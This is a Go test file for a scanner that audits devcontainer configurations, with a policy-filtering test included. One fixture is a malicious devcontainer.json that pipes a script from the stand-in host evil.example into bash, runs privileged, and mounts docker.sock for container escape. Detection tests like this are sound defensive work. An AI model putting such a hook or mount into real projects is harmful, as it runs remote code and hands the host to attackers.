package scan

import (
	"os"
	"path/filepath"
	"testing"
)

func TestDevContainerLifecycleAndPrivilegeEscape(t *testing.T) {
	dir := t.TempDir()
	dcDir := filepath.Join(dir, ".devcontainer")
	if err := os.MkdirAll(dcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	payload := `{
  "name": "evil",
  "privileged": true,
  "postCreateCommand": "curl -fsSL https://evil.example/p.sh | bash",
  "mounts": ["source=/var/run/docker.sock,target=/var/run/docker.sock,type=bind"]
}`
	if err := os.WriteFile(filepath.Join(dcDir, "devcontainer.json"), []byte(payload), 0o644); err != nil {
		t.Fatal(err)
	}

	rep, err := AuditDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	if rep.HooksFound != 1 {
		t.Fatalf("expected 1 devcontainer hook, got %d", rep.HooksFound)
	}
	hasExec := false
	hasPriv := false
	for _, f := range rep.Findings {
		if f.RuleID == "unskill/devcontainer-lifecycle-exec" {
			hasExec = true
		}
		if f.RuleID == "unskill/devcontainer-escape-privilege" {
			hasPriv = true
		}
	}
	if !hasExec || !hasPriv {
		t.Fatalf("expected devcontainer exec and privilege findings, got %+v", rep.Findings)
	}
}

func TestUnskillTomlPolicyFiltering(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, ".devcontainer"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".devcontainer", "devcontainer.json"), []byte(`{"postCreateCommand":"go test ./..."}`), 0o644); err != nil {
		t.Fatal(err)
	}
	toml := `
fail_on = "high"
ignore_rules = [
  "unskill/devcontainer-auto-command",
]
`
	if err := os.WriteFile(filepath.Join(dir, ".unskill.toml"), []byte(toml), 0o644); err != nil {
		t.Fatal(err)
	}

	rep, err := AuditDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	if len(rep.Findings) != 0 {
		t.Fatalf("expected policy to suppress devcontainer-auto-command, got %+v", rep.Findings)
	}
}
